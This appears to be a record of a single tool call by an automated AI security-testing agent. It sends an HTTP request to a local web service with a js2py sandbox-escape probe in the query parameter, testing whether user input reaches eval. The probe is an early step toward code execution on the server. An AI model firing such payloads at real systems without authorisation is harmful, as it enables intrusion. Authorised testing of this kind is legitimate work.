# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if response differs from standard TypeError (proving user input reaches eval); failure if same TypeError confirms eval path unreachable","directly_call_identifier":"test_js2py_escape_getownprops","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query-params":"name=Object.getOwnPropertyNames({}).__getattribute__(\"__class__\")","show-request":"no","timeout":10,"url":"http://127.0.0.1:32801/page"}}
```

